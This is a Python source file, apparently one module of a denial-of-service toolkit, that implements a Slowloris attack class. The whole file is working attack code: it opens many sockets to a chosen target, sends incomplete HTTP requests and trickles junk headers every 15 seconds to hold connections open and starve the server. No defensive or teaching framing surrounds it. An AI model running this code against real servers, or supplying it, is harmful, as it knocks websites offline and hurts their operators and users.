# methods/slowloris.py
import socket
import threading
import time
import random

class Slowloris:
    def __init__(self, target, port, duration, sockets):
        self.target = target
        self.port = port
        self.duration = duration
        self.sockets = sockets
        self.running = False
        
    def create_socket(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(4)
        
        try:
            sock.connect((self.target, self.port))
            
            sock.send(f"GET /?{random.randint(0,2000)} HTTP/1.1\r\n".encode())
            sock.send(f"Host: {self.target}\r\n".encode())
            sock.send("User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n".encode())
            sock.send("Accept-language: en-US,en,q=0.5\r\n".encode())
            
            return sock
        except:
            return None
    
    def attack(self):
        socket_list = []
        
        for _ in range(self.sockets):
            sock = self.create_socket()
            if sock:
                socket_list.append(sock)
        
        while self.running and socket_list:
            for sock in socket_list:
                try:
                    sock.send(f"X-a: {random.randint(1,5000)}\r\n".encode())
                except:
                    socket_list.remove(sock)
                    new_sock = self.create_socket()
                    if new_sock:
                        socket_list.append(new_sock)
            
            time.sleep(15)
        
        for sock in socket_list:
            sock.close()
    
    def start(self):
        self.running = True
        attack_thread = threading.Thread(target=self.attack)
        attack_thread.daemon = True
        attack_thread.start()
        
        time.sleep(self.duration)
        self.running = False